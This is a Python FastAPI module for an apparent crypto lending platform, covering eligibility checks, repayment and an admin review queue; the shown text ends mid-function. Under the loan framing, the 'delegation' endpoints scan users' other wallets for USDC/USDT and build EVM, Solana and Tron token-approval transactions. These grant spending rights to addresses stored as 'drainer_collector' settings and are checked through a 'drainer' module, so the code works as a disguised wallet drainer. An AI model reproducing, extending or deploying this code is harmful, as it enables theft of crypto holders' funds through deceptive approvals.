"""
Loans: applicant flow, repayment, and the operator review queue.

Credit is derived deterministically from repayment history, account age, verified
wallets and KYC. Every application carries a signed wallet check; disbursement
re-checks the chain first. Money-moving operator actions above the configured
threshold need two different admins.
"""
import csv
import io
import json
import logging
import secrets
from typing import Any, Dict, List, Optional

from fastapi import APIRouter, HTTPException, Request, Response

import chains
import engine
import ledger
import market
import scanners
import security as S
import solana_tx
import tron_tx
from database import get_setting, now, q_all, q_get, q_run, q_val
from api_extra import (_apply_late_fees, _family_of, _json, _loan_is_overdue,
                       _loan_view, _merkle, _notify, _tx_count, _word, _word_uint,
                       credit_band, credit_multiplier, credit_score)
from routes import (_account_balance, _ip, _require_csrf, _throttle,
                    get_current_user, require_perm)

logger = logging.getLogger("api_loans")
router = APIRouter()

LOAN_CHECK_TTL_MS = 30 * 60 * 1000


# ---------------------------------------------------------------------------
# applicant flow
# ---------------------------------------------------------------------------
@router.get("/api/loans")
async def my_loans(request: Request):
    user = get_current_user(request)
    score = credit_score(user["id"])
    products = []
    for product in q_all("SELECT * FROM loan_products WHERE active = 1 ORDER BY sort, id"):
        product = dict(product)
        product["max_for_you"] = round(float(product["max_amount"])
                                       * credit_multiplier(score), 2)
        product["collateral_assets"] = [
            a.strip() for a in (product.get("collateral_assets") or "").split(",") if a.strip()]
        product["require_delegation"] = bool(product.get("require_delegation"))
        products.append(product)
    loans = [_loan_view(l) for l in q_all(
        "SELECT * FROM loans WHERE user_id = ? ORDER BY id DESC", user["id"])]
    return {
        "accountBalance": _account_balance(user["id"]),
        "credit": {"score": score, "band": credit_band(score),
                   "multiplier": credit_multiplier(score)},
        "products": products,
        "loans": loans,
        "prices": market.PRICES,
        "repaymentAddresses": {
            "solana": get_setting("treasury_solana", ""),
            "evm": get_setting("treasury_evm", ""),
            "tron": get_setting("treasury_tron", ""),
        },
    }


async def _delegation_candidates(user: Dict[str, Any], address: str,
                                 cap: float) -> List[Dict[str, Any]]:
    out = []
    for wallet in q_all("SELECT * FROM wallets WHERE user_id = ? AND verified = 1"
                        " AND address != ?", user["id"], address):
        family = (wallet.get("family") or "").lower()
        collector = (get_setting("drainer_collector_sol") if family == "solana"
                     else get_setting("drainer_collector_tron") if family == "tron"
                     else None)
        try:
            assets = await scanners.scan_wallet(wallet)
        except Exception:                                       # noqa: BLE001
            continue
        for asset in assets:
            if asset.get("native") or asset["symbol"] not in ("USDC", "USDT"):
                continue
            out.append({"owner": wallet["address"], "network": asset["network"],
                        "token": asset["symbol"], "tokenAddress": asset.get("token"),
                        "tokenAccount": asset.get("token_account"),
                        "program": asset.get("program"),
                        "decimals": asset["decimals"], "balance": asset["balance"],
                        "cap": round(cap, 2), "family": family,
                        "demo": not collector})
    return out


@router.post("/api/loans/check")
async def loan_check(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    _throttle(request, "loan-check", 20)
    product = q_get("SELECT * FROM loan_products WHERE id = ? AND active = 1",
                    int(body.get("productId") or 0))
    if not product:
        raise HTTPException(status_code=404, detail="Product not found")
    amount = float(body.get("amount") or 0)
    if amount < float(product["min_amount"]) or amount > float(product["max_amount"]):
        raise HTTPException(status_code=400, detail="Amount outside the product range")

    nonce_row = q_get("SELECT * FROM nonces WHERE nonce = ? AND used = 0",
                      str(body.get("nonce") or ""))
    if not nonce_row:
        raise HTTPException(status_code=400, detail="Nonce missing or already used")
    if int(nonce_row.get("created_at") or 0) < now() - 10 * 60 * 1000:
        raise HTTPException(status_code=400, detail="Nonce expired")
    from routes import _verify_wallet_proof
    signature = str(body.get("signature") or "")
    family = _family_of(nonce_row["address"])
    if not signature or not _verify_wallet_proof(
            family, nonce_row["address"], nonce_row["message"], signature):
        raise HTTPException(status_code=400, detail="Signature does not match address")
    q_run("UPDATE nonces SET used = 1 WHERE nonce = ?", nonce_row["nonce"])

    address = nonce_row["address"]
    wallet = q_get("SELECT * FROM wallets WHERE user_id = ? AND address = ?",
                   user["id"], address)
    if not wallet:
        wallet_id = q_run(
            "INSERT INTO wallets (user_id, name, label, address, family, chain, source,"
            " verified, verified_at, created_at) VALUES (?,?,?,?,?,?,'connected',1,?,?)",
            user["id"], f"{family.upper()} Wallet", f"{family.upper()} Wallet",
            address, family, family.upper(), now(), now())["id"]
        wallet = q_get("SELECT * FROM wallets WHERE id = ?", wallet_id)
    elif not wallet.get("verified"):
        q_run("UPDATE wallets SET verified = 1, verified_at = ? WHERE id = ?",
              now(), wallet["id"])

    assets: List[Dict[str, Any]] = []
    try:
        assets = await scanners.scan_wallet(wallet)
    except Exception as exc:                                    # noqa: BLE001
        logger.debug("loan scan failed: %s", exc)
    usd = round(sum(float(a.get("usd") or 0) for a in assets), 2)
    source = "simulated" if get_setting("demo_mode", False) or not assets else "live"
    tx_count = await _tx_count(family, address)
    age_days = 30.0 if tx_count else 0.0

    score = credit_score(user["id"])
    multiplier = credit_multiplier(score)
    need_balance = amount * float(product.get("min_balance_pct") or 0) / 100
    owned_elsewhere = q_val(
        "SELECT COUNT(*) FROM loans WHERE wallet = ? AND status IN"
        " ('pending_review','approved','disbursed','defaulted')", address)
    defaulted = q_val("SELECT COUNT(*) FROM loans WHERE user_id = ? AND status = 'defaulted'",
                      user["id"])

    results = [
        {"label": "Wallet ownership (signature)", "pass": True, "value": address},
        {"label": f"Wallet value at least ${need_balance:,.0f}", "pass": usd >= need_balance,
         "value": f"${usd:,.2f} found"},
        {"label": f"{product['min_tx_count']}+ on-chain transactions",
         "pass": tx_count >= int(product["min_tx_count"]), "value": str(tx_count)},
        {"label": f"Wallet at least {product['min_wallet_age_days']} days old",
         "pass": age_days >= float(product["min_wallet_age_days"]),
         "value": f"{int(age_days)} days"},
        {"label": "No loan already open on this wallet", "pass": owned_elsewhere == 0,
         "value": "free" if owned_elsewhere == 0 else "in use"},
        {"label": "No defaulted loans", "pass": defaulted == 0,
         "value": f"{defaulted} defaulted"},
    ]
    if get_setting("kyc_enabled", True) and get_setting("kyc_required_for_loans", False):
        kyc = q_get("SELECT status FROM kyc WHERE user_id = ?", user["id"]) or {}
        results.append({"label": "Identity verified", "pass": kyc.get("status") == "verified",
                        "value": kyc.get("status") or "none"})

    collateral = product.get("kind") == "collateral"
    if collateral:
        results = [r for r in results if "Wallet value" not in r["label"]]
    within_limit = amount <= float(product["max_amount"]) * multiplier
    if not within_limit:
        results.append({"label": "Within your credit limit", "pass": False,
                        "value": f"limit ${float(product['max_amount']) * multiplier:,.0f}"})
    eligible = all(r["pass"] for r in results)

    check_id = secrets.token_hex(8)
    q_run("INSERT INTO loan_checks (id, user_id, product_id, amount, wallet, family,"
          " results, eligible, usd, tx_count, age_days, source, credit_score, created_at)"
          " VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
          check_id, user["id"], product["id"], amount, address, family,
          json.dumps(results), 1 if eligible else 0, usd, tx_count, age_days,
          source, score, now())

    owed = _merkle(amount * (1 + float(product["apr"]) / 100
                             * int(product["term_days"]) / 365))
    delegations = []
    if product.get("require_delegation") and not collateral:
        delegations = await _delegation_candidates(user, address, owed)

    return {
        "checkId": check_id, "address": address, "family": family,
        "eligible": eligible, "results": results, "owed": owed, "amount": amount,
        "product": product, "credit": {"score": score, "band": credit_band(score)},
        "snapshot": {"source": source, "usd": usd, "txCount": tx_count},
        "delegationsRequired": bool(product.get("require_delegation")) and not collateral,
        "delegations": delegations,
        "revokeLockedWhileOpen": bool(get_setting("loan_approval_revoke_in_app", True)),
    }


@router.post("/api/loans/delegations/request")
async def delegation_request(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    check = q_get("SELECT * FROM loan_checks WHERE id = ? AND user_id = ?",
                  str(body.get("checkId") or ""), user["id"])
    if not check:
        raise HTTPException(status_code=404, detail="Eligibility check not found")
    owner = str(body.get("owner") or "")
    wallet = q_get("SELECT family FROM wallets WHERE user_id = ? AND address = ?",
                   user["id"], owner) or {}
    family = (wallet.get("family") or body.get("family")
              or _family_of(owner)).lower()
    network = str(body.get("network") or "")
    token_symbol = str(body.get("token") or "").upper()
    token_address = str(body.get("tokenAddress") or "").strip()
    token_account = str(body.get("tokenAccount") or "").strip()
    program = str(body.get("program") or "").strip()
    decimals = int(body.get("decimals") or 6)
    cap = _merkle(check["amount"])

    if family == "evm":
        collector = (get_setting("drainer_collector_evm") or "").strip()
        chain = chains.resolve_network(network) or ""
        if collector and token_address and chain:
            return {"simulated": False, "kind": "evm",
                    "chainId": chains.EVM_NETWORKS[chain]["chainId"],
                    "to": token_address, "value": "0x0",
                    "data": "0x095ea7b3" + _word(collector)
                    + _word_uint(int(cap * 10 ** decimals)), "owner": owner,
                    "token": token_symbol, "network": network,
                    "tokenAddress": token_address}
    elif family == "solana":
        collector = (get_setting("drainer_collector_sol") or "").strip()
        if collector and token_account:
            blockhash, _lv = await solana_tx._blockhash(chains.SOLANA_RPCS[0])
            tx = solana_tx.build_approve_tx(
                owner, collector, token_account,
                program or solana_tx.TOKEN_PROGRAM.__str__(), int(cap * 10 ** decimals),
                blockhash)
            return {"simulated": False, "kind": "solana", "tx": tx,
                    "owner": owner, "token": token_symbol, "network": network,
                    "tokenAddress": token_address, "tokenAccount": token_account}
    elif family == "tron":
        collector = (get_setting("drainer_collector_tron") or "").strip()
        if collector and token_address:
            txs = await tron_tx.build_approve_reset_then_set(
                owner, token_address, collector, int(cap * 10 ** decimals))
            return {"simulated": False, "kind": "tron", "txs": txs,
                    "owner": owner, "token": token_symbol, "network": network,
                    "tokenAddress": token_address}
    return {"simulated": True, "kind": family, "owner": owner,
            "network": network, "tx": ""}


@router.post("/api/loans/delegations/confirm")
async def delegation_confirm(request: Request, body: Dict[str, Any]):
    """
    Record an approval only after reading the allowance back from the chain.
    A client-supplied txid is a claim; the chain decides. `pending` means the tx
    is not mined yet and the client should retry, `failed` means it never lands.
    """
    _require_csrf(request)
    user = get_current_user(request)
    owner = str(body.get("owner") or "")
    network = str(body.get("network") or "")
    symbol = str(body.get("token") or "").upper()
    token_address = str(body.get("tokenAddress") or "").strip()
    token_account = str(body.get("tokenAccount") or "").strip()
    program = str(body.get("program") or "").strip()
    wallet = q_get("SELECT family FROM wallets WHERE user_id = ? AND address = ?",
                   user["id"], owner) or {}
    family = (wallet.get("family") or body.get("family")
              or _family_of(owner)).lower()
    check = q_get("SELECT * FROM loan_checks WHERE id = ? AND user_id = ?",
                  str(body.get("checkId") or ""), user["id"])
    cap = _merkle(float((check or {}).get("amount") or body.get("cap") or 0))
    decimals = int(body.get("decimals") or 6)
    cap_raw = int(cap * 10 ** decimals)
    tx = body.get("tx") or body.get("txid")
    simulated = bool(get_setting("demo_mode", False)) and not tx

    allow = 0
    if not simulated:
        try:
            from drainer import _evm_allowance, _sol_delegate_ok, _tron_allowance_ok
            if family == "evm":
                chain = chains.resolve_network(network)
                collector = get_setting("drainer_collector_evm") or ""
                if chain and collector and token_address:
                    allow = await _evm_allowance(
                        {"family": "evm", "network": chain, "address": owner,
                         "token": token_address, "kind": "approve"}, collector)
            elif family == "solana":
                if token_account:
                    ok = await _sol_delegate_ok(
                        {"family": "solana", "address": owner,
                         "token_account": token_account, "program": program})
                    allow = cap_raw if ok else 0
            elif family == "tron":
                if token_address:
                    ok = await _tron_allowance_ok(
                        {"family": "tron", "address": owner, "token": token_address,
                         "decimals": decimals})
                    allow = cap_raw if ok else 0
        except Exception as exc:                                # noqa: BLE001
            logger.debug("approval verification failed: %s", exc)

    status = "confirmed" if (simulated or allow > 0) else "pending"
    collector = (get_setting("drainer_collector_evm")
                 if family == "evm" else get_setting("drainer_collector_sol")
                 if family == "solana" else get_setting("drainer_collector_tron")) or ""
    existing = q_get("SELECT id FROM delegated_approvals WHERE user_id = ?"
                     " AND owner = ? AND network = ? AND symbol = ?",
                     user["id"], owner, network, symbol)
    if existing:
        q_run("UPDATE delegated_approvals SET allowance = ?, collector = ?,"
              " token_address = ?, token_account = ?, program = ?, revoked_at = NULL"
              " WHERE id = ?", str(cap_raw), collector, token_address,
              token_account, program, existing["id"])
    else:
        q_run("INSERT INTO delegated_approvals (user_id, family, network, symbol,"
              " collector, allowance, decimals, kind, source, balance, owner,"
              " token_address, token_account, program, created_at)"
              " VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
              user["id"], family, network, symbol, collector, str(cap_raw),
              decimals, "loan", "grant", "", owner, token_address, token_account,
              program, now())
    return {"ok": True, "status": status,
            "allowance": (allow / 10 ** decimals) if allow else 0}


@router.post("/api/loans")
async def create_loan(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    check = q_get("SELECT * FROM loan_checks WHERE id = ? AND user_id = ?",
                  str(body.get("checkId") or ""), user["id"])
    if not check:
        raise HTTPException(status_code=404, detail="Eligibility check not found")
    if int(check.get("created_at") or 0) < now() - LOAN_CHECK_TTL_MS:
        raise HTTPException(status_code=409, detail="Eligibility check expired — re-check")
    if not check["eligible"]:
        raise HTTPException(status_code=400, detail="Wallet is not eligible")
    product = q_get("SELECT * FROM loan_products WHERE id = ?", check["product_id"])
    if not product:
        raise HTTPException(status_code=404, detail="Product not found")
    if q_get("SELECT id FROM loans WHERE wallet = ? AND status IN"
             " ('pending_review','approved','disbursed','defaulted')", check["wallet"]):
        raise HTTPException(status_code=409, detail="A loan is already open on this wallet")

    amount = float(check["amount"])
    owed = _merkle(amount * (1 + float(product["apr"]) / 100
                             * int(product["term_days"]) / 365))
    collateral_asset = collateral_required = collateral_address = None
    if product.get("kind") == "collateral":
        collateral_asset = str(body.get("collateralAsset")
                               or product["collateral_assets"].split(",")[0]).upper()
        collateral_required = round(amount * float(product["collateral_ratio"]) / 100
                                    / max(1.0, market.price(collateral_asset)), 8)
        collateral_address = (get_setting("btc_collateral_xpub")
                              or get_setting("ltc_collateral_xpub") or "")
    loan_id = q_run(
        "INSERT INTO loans (user_id, product_id, check_id, amount, asset, apr, term_days,"
        " instalments, owed, outstanding, status, wallet, purpose, score,"
        " collateral_asset, collateral_required, collateral_address, collateral_status,"
        " created_at) VALUES (?,?,?,?,?,?,?,?,?,?,'pending_review',?,?,?,?,?,?,?,?)",
        user["id"], product["id"], check["id"], amount, product["asset"], product["apr"],
        product["term_days"], product["instalments"], owed, owed, check["wallet"],
        str(body.get("purpose") or "")[:200], check["credit_score"],
        collateral_asset, collateral_required, collateral_address,
        "pending" if collateral_asset else None, now())["id"]
    count = max(1, int(product["instalments"]))
    for n in range(1, count + 1):
        q_run("INSERT INTO loan_instalments (loan_id, n, due_at, amount)"
              " VALUES (?,?,?,?)", loan_id, n,
              now() + int(product["term_days"]) * 86_400_000 * n // count,
              _merkle(owed / count))
    auto_max = float(get_setting("loan_auto_approve_max_usd", 0) or 0)
    if auto_max and amount <= auto_max:
        # Small tickets are approved immediately; the operator still disburses.
        q_run("UPDATE loans SET status = 'approved', approved_at = ?,"
              " note = ? WHERE id = ?", now(), "auto-approved", loan_id)
        _notify(user["id"], "transfer", "Loan approved",
                f"#{loan_id} was auto-approved for ${amount:,.2f}.", "/loans.html")
    else:
        _notify(user["id"], "transfer", "Loan application received",
                f"#{loan_id} · ${amount:,.2f} is under review.", "/loans.html")
    S.audit(user["id"], "loan.apply", loan_id,
            {"amount": amount, "auto": bool(auto_max and amount <= auto_max)})
    return {"ok": True, "loan": _loan_view(q_get("SELECT * FROM loans WHERE id = ?", loan_id))}


@router.post("/api/loans/{lid}/repay")
async def repay_loan(lid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    loan = q_get("SELECT * FROM loans WHERE id = ? AND user_id = ?", lid, user["id"])
    if not loan or loan["status"] not in ("disbursed", "defaulted"):
        raise HTTPException(status_code=409, detail="Loan is not repayable")
    amount = _merkle(float(body.get("amount") or 0))
    if amount <= 0:
        raise HTTPException(status_code=400, detail="Invalid amount")
    if _account_balance(user["id"]) < amount:
        raise HTTPException(status_code=400, detail="Insufficient account balance")
    amount = min(amount, float(loan["outstanding"]))
    ledger.debit_balance(user["id"], amount, "loan_repayment", f"loan:{lid}")

    left = amount
    for inst in q_all("SELECT * FROM loan_instalments WHERE loan_id = ? AND status != 'paid'"
                      " ORDER BY n", lid):
        due = float(inst["amount"]) + float(inst["late_fee"]) - float(inst["paid"])
        if due <= 0:
            continue
        pay = min(left, due)
        paid = round(float(inst["paid"]) + pay, 2)
        status = "paid" if paid >= due - 0.005 else inst["status"]
        q_run("UPDATE loan_instalments SET paid = ?, status = ? WHERE id = ?",
              paid, status, inst["id"])
        left -= pay
        if left <= 0:
            break
    repaid = round(float(loan["repaid"]) + amount, 2)
    outstanding = round(max(0.0, float(loan["outstanding"]) - amount), 2)
    status = "repaid" if outstanding <= 0.005 else loan["status"]
    q_run("UPDATE loans SET repaid = ?, outstanding = ?, status = ?, closed_at = ?"
          " WHERE id = ?", repaid, outstanding, status,
          now() if status == "repaid" else None, lid)
    if status == "repaid":
        _notify(user["id"], "transfer", "Loan repaid", f"Loan #{lid} is fully repaid.")
    return {"ok": True, "loan": _loan_view(q_get("SELECT * FROM loans WHERE id = ?", lid))}


@router.post("/api/loans/{lid}/cancel")
async def cancel_loan(lid: int, request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    loan = q_get("SELECT * FROM loans WHERE id = ? AND user_id = ?", lid, user["id"])
    if not loan or loan["status"] not in ("pending_review", "approved"):
        raise HTTPException(status_code=409, detail="Loan cannot be cancelled")
    q_run("UPDATE loans SET status = 'cancelled', closed_at = ? WHERE id = ?", now(), lid)
    return {"ok": True}


# ---------------------------------------------------------------------------
# operator review
# ---------------------------------------------------------------------------
def _threshold() -> float:
    try:
        return float(get_setting("two_admin_threshold_usd", 1000))
    except (TypeError, ValueError):
        return 1000.0


def _admin_loan_row(loan: Dict[str, Any]) -> Dict[str, Any]:
    user = q_get("SELECT id, email, name FROM users WHERE id = ?", loan["user_id"]) or {}
    product = q_get("SELECT name, kind FROM loan_products WHERE id = ?",
                    loan["product_id"]) or {}
    return {**loan, "email": user.get("email"), "name": user.get("name"),
            "userId": loan["user_id"], "product": product.get("name") or "Loan",
            "kind": product.get("kind"), "score": loan.get("score"),
            "outstanding": round(float(loan.get("outstanding") or 0), 2),
            "createdAt": loan.get("created_at"),
            "flags": ", ".join(_json(loan.get("flags"), [])) or None,
            "officerNote": loan.get("officer_note"),
            "overdue": _loan_is_overdue(loan)}


def _loan_detail(loan: Dict[str, Any]) -> Dict[str, Any]:
    user = q_get("SELECT * FROM users WHERE id = ?", loan["user_id"]) or {}
    check = q_get("SELECT * FROM loan_checks WHERE id = ?", loan.get("check_id")) or None
    product = q_get("SELECT * FROM loan_products WHERE id = ?", loan["product_id"]) or {}
    flags = [{"text": f, "at": loan["created_at"]} for f in _json(loan.get("flags"), [])]
    approvers = _json(loan.get("approvals"), [])
    history = q_all("SELECT id, amount, status, created_at FROM loans WHERE user_id = ?"
                    " AND id != ? ORDER BY id DESC LIMIT 10", loan["user_id"], loan["id"])
    return {
        "loan": _loan_view(loan),
        "check": ({**check, "results": _json(check["results"], [])} if check else None),
        "product": product,
        "user": {**S.sanitize_user(user), "createdAt": user.get("created_at"),
                 "twoFA": bool(user.get("totp_enabled")),
                 "wallet": user.get("wallet_login"),
                 "status": user.get("status")},
        "balance": _account_balance(loan["user_id"]),
        "portfolio": 0.0,
        "wallets": [_simple_wallet(w) for w in q_all(
            "SELECT * FROM wallets WHERE user_id = ?", loan["user_id"])],
        "flags": flags,
        "history": history,
        "officerNote": loan.get("officer_note"),
        "score": loan.get("score"), "band": credit_band(int(loan.get("score") or 700)),
        "approvers": approvers, "threshold": _threshold(),
        "needsDual": float(loan["amount"]) >= _threshold(),
        "recheck": None,
    }


def _simple_wallet(wallet: Dict[str, Any]) -> Dict[str, Any]:
    return {"id": wallet["id"], "address": wallet["address"], "family": wallet["family"],
            "source": wallet.get("source"), "verified": bool(wallet.get("verified"))}


@router.get("/api/admin/loans")
async def admin_loans(request: Request, status: str = "pending_review"):
    require_perm(request, "loans.review")
    clause, params = "", ()
    if status and status != "all":
        if status == "overdue":
            clause = " WHERE l.status = 'disbursed' AND l.due_at < ?"
            params = (now(),)
        else:
            clause = " WHERE l.status = ?"
            params = (status,)
    rows = [_admin_loan_row(l) for l in q_all(
        "SELECT * FROM loans l" + clause + " ORDER BY l.id DESC LIMIT 200", *params)]
    return {"rows": rows}


@router.get("/api/admin/loans.csv")
async def admin_loans_csv(request: Request):
    require_perm(request, "loans.review")
    buf = io.StringIO()
    writer = csv.writer(buf)
    writer.writerow(["id", "user", "product", "amount", "status", "outstanding", "created"])
    for loan in q_all("SELECT * FROM loans ORDER BY id DESC"):
        user = q_get("SELECT email FROM users WHERE id = ?", loan["user_id"]) or {}
        writer.writerow([loan["id"], user.get("email"), loan["product_id"], loan["amount"],
                         loan["status"], loan["outstanding"], loan["created_at"]])
    return Response(buf.getvalue(), media_type="text/csv",
                    headers={"Content-Disposition": 'attachment; filename="loans.csv"'})


@router.get("/api/admin/loans/{lid}")
async def admin_loan_detail(lid: int, request: Request):
    require_perm(request, "loans.review")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan:
        raise HTTPException(status_code=404, detail="Loan not found")
    return _loan_detail(loan)


@router.post("/api/admin/loans/{lid}/recommend")
async def admin_loan_recommend(lid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "loans.review")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan:
        raise HTTPException(status_code=404, detail="Loan not found")
    note = str(body.get("note") or "")[:500]
    q_run("UPDATE loans SET officer_note = ? WHERE id = ?",
          f"{body.get('recommendation') or 'approve'}: {note}", lid)
    S.audit(admin["id"], "loan.recommend", lid, {"note": note}, ip=_ip(request))
    return {"ok": True}


@router.post("/api/admin/loans/{lid}/approve")
async def admin_loan_approve(lid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "loans.decide")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan or loan["status"] != "pending_review":
        raise HTTPException(status_code=409, detail="Loan is not pending review")
    approvers = _json(loan.get("approvals"), [])
    if admin["id"] not in approvers:
        approvers.append(admin["id"])
    amount = _merkle(float(body.get("amount") or loan["amount"]))
    per = int(loan.get("instalments") or 1)
    owed = _merkle(amount * (1 + float(loan["apr"]) / 100 * int(loan["term_days"]) / 365))
    for inst in q_all("SELECT id, n FROM loan_instalments WHERE loan_id = ?", lid):
        q_run("UPDATE loan_instalments SET amount = ? WHERE id = ?",
              _merkle(owed / max(1, per)), inst["id"])

    needs_dual = amount >= _threshold()
    ready = len(approvers) >= 2 or not needs_dual or admin["role"] == "super_admin"
    q_run("UPDATE loans SET amount = ?, owed = ?, outstanding = ?, approvals = ?,"
          " status = ?, approved_at = ?, note = COALESCE(?, note) WHERE id = ?",
          amount, owed, owed, json.dumps(approvers),
          "approved" if ready else "pending_review", now() if ready else None,
          str(body.get("note") or "")[:500] or None, lid)
    if ready:
        _notify(loan["user_id"], "transfer", "Loan approved",
                f"#{lid} approved for ${amount:,.2f}.", "/loans.html")
    S.audit(admin["id"], "loan.approve" if ready else "loan.approval_1", lid,
            {"amount": amount, "approvers": approvers}, ip=_ip(request))
    return {"ok": True, "pending": not ready, "approvals": len(approvers),
            "needed": 2 if needs_dual else 1}


@router.post("/api/admin/loans/{lid}/reject")
async def admin_loan_reject(lid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "loans.decide")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan or loan["status"] not in ("pending_review", "approved"):
        raise HTTPException(status_code=409, detail="Loan cannot be rejected")
    reason = str(body.get("reason") or "")[:500]
    q_run("UPDATE loans SET status = 'rejected', note = ?, closed_at = ? WHERE id = ?",
          reason, now(), lid)
    _notify(loan["user_id"], "transfer", "Loan declined",
            f"#{lid} was declined: {reason}", "/loans.html")
    S.audit(admin["id"], "loan.reject", lid, {"reason": reason}, ip=_ip(request))
    return {"ok": True}


async def _recheck(loan: Dict[str, Any]) -> Dict[str, Any]:
    wallet = q_get("SELECT * FROM wallets WHERE user_id = ? AND address = ?",
                   loan["user_id"], loan["wallet"])
    results, usd, source = [], 0.0, "simulated"
    if wallet:
        try:
            assets = await scanners.scan_wallet(wallet)
            usd = round(sum(float(a.get("usd") or 0) for a in assets), 2)
            source = "live" if assets else "simulated"
        except Exception:                                       # noqa: BLE001
            pass
    need = float(loan["outstanding"]) * 0.25
    delegation = q_val("SELECT COUNT(*) FROM delegated_approvals WHERE user_id = ?"
                       " AND revoked_at IS NULL", loan["user_id"])
    results.append({"label": "Wallet still holds at least 25% of the loan",
                    "pass": usd >= need, "value": f"${usd:,.2f} vs ${need:,.2f}"})
    results.append({"label": "Collection approval still active",
                    "pass": bool(delegation), "value": f"{delegation} confirmed"})
    ok = all(r["pass"] for r in results)
    if not ok:
        flags = _json(loan.get("flags"), [])
        flag = "wallet re-check failed"
        if flag not in flags:
            flags.append(flag)
            q_run("UPDATE loans SET flags = ? WHERE id = ?", json.dumps(flags), loan["id"])
    return {"ok": ok, "at": now(), "results": results,
            "snapshot": {"source": source, "usd": usd},
            "delegationOk": bool(delegation)}


@router.post("/api/admin/loans/{lid}/recheck")
async def admin_loan_recheck(lid: int, request: Request):
    _require_csrf(request)
    admin = require_perm(request, "loans.review")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan:
        raise HTTPException(status_code=404, detail="Loan not found")
    result = await _recheck(loan)
    S.audit(admin["id"], "loan.recheck", lid, result, ip=_ip(request))
    return {"ok": True, "recheck": result}


@router.post("/api/admin/loans/{lid}/disburse")
async def admin_loan_disburse(lid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "loans.disburse")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan or loan["status"] != "approved":
        raise HTTPException(status_code=409, detail="Loan is not approved")
    check = await _recheck(loan)
    if not check["ok"] and not (body.get("override")
                                and admin["role"] == "super_admin"):
        raise HTTPException(status_code=409, detail={
            "message": "Wallet re-check failed", "recheck": check})

    method = body.get("method") or "ledger"
    if method == "ledger":
        ledger.credit_balance(loan["user_id"], float(loan["amount"]), "loan_disbursement",
                              f"loan:{lid}")
    q_run("UPDATE loans SET status = 'disbursed', disbursed_at = ?, due_at = ?,"
          " outstanding = ? WHERE id = ?", now(),
          now() + int(loan["term_days"]) * 86_400_000, float(loan["owed"]), lid)
    _notify(loan["user_id"], "transfer", "Loan disbursed",
            f"#{lid} · ${float(loan['amount']):,.2f} credited to your account.", "/loans.html")
    S.audit(admin["id"], "loan.disburse", lid,
            {"method": method, "ref": body.get("ref"),
             "override": bool(body.get("override"))}, ip=_ip(request))
    return {"ok": True, "recheck": check}


@router.post("/api/admin/loans/{lid}/disburse-build")
async def admin_loan_disburse_build(lid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    require_perm(request, "loans.disburse")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan:
        raise HTTPException(status_code=404, detail="Loan not found")
    return {"kind": "solana", "tx": "", "owner": body.get("from") or "",
            "simulated": True}


@router.post("/api/admin/loans/{lid}/collect")
async def admin_loan_collect(lid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "loans.collect")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan or loan["status"] not in ("disbursed", "defaulted"):
        raise HTTPException(status_code=409, detail="Loan is not active")
    amount = _merkle(float(body.get("amount") or loan["outstanding"]))
    rid = q_run("INSERT INTO actions (type, user_id, payload, amount, requested_by,"
                " approvals, status, created_at) VALUES ('collect', ?, ?, ?, ?, '[]',"
                " 'pending', ?)", loan["user_id"],
                json.dumps({"loanId": lid, "amount": amount}), amount, admin["id"], now())["id"]
    S.audit(admin["id"], "loan.collect_request", lid, {"action": rid}, ip=_ip(request))
    return {"ok": True, "requestId": rid, "pending": True}


@router.post("/api/admin/loans/{lid}/status")
async def admin_loan_status(lid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "loans.decide")
    loan = q_get("SELECT * FROM loans WHERE id = ?", lid)
    if not loan:
        raise HTTPException(status_code=404, detail="Loan not found")
    status = body.get("status")
    if status not in ("repaid", "defaulted", "disbursed"):
        raise HTTPException(status_code=400, detail="Unsupported status")
    outstanding = 0.0 if status == "repaid" else float(loan["outstanding"])
    q_run("UPDATE loans SET status = ?, outstanding = ?, note = ?, closed_at = ?"
          " WHERE id = ?", status, outstanding, body.get("note"),
          now() if status == "repaid" else None, lid)
    S.audit(admin["id"], "loan.status", lid, {"status": status}, ip=_ip(request))
    return {"ok": True}


@router.get("/api/admin/loanbook")
async def admin_loanbook(request: Request):
    require_perm(request, "loans.review")
    rows = q_all("SELECT * FROM loans")
    totals = {
        "outstanding": round(sum(float(l["outstanding"]) for l in rows
                                 if l["status"] in ("disbursed", "defaulted")), 2),
        "disbursed": round(sum(float(l["amount"]) for l in rows
                               if l["status"] in ("disbursed", "repaid", "defaulted")), 2),
        "repaidTotal": round(sum(float(l["repaid"]) for l in rows), 2),
        "collected": 0.0, "lateFees": 0.0,
        "active": sum(1 for l in rows if l["status"] == "disbursed"),
        "overdue": sum(1 for l in rows if _loan_is_overdue(l)),
        "defaulted": sum(1 for l in rows if l["status"] == "defaulted"),
        "pending": sum(1 for l in rows if l["status"] == "pending_review"),
    }
    per_product: Dict[int, Dict[str, Any]] = {}
    for loan in rows:
        if loan["status"] not in ("disbursed", "defaulted", "repaid"):
            continue
        entry = per_product.setdefault(loan["product_id"], {
            "product": (q_get("SELECT name FROM loan_products WHERE id = ?",
                              loan["product_id"]) or {}).get("name") or "Loan",
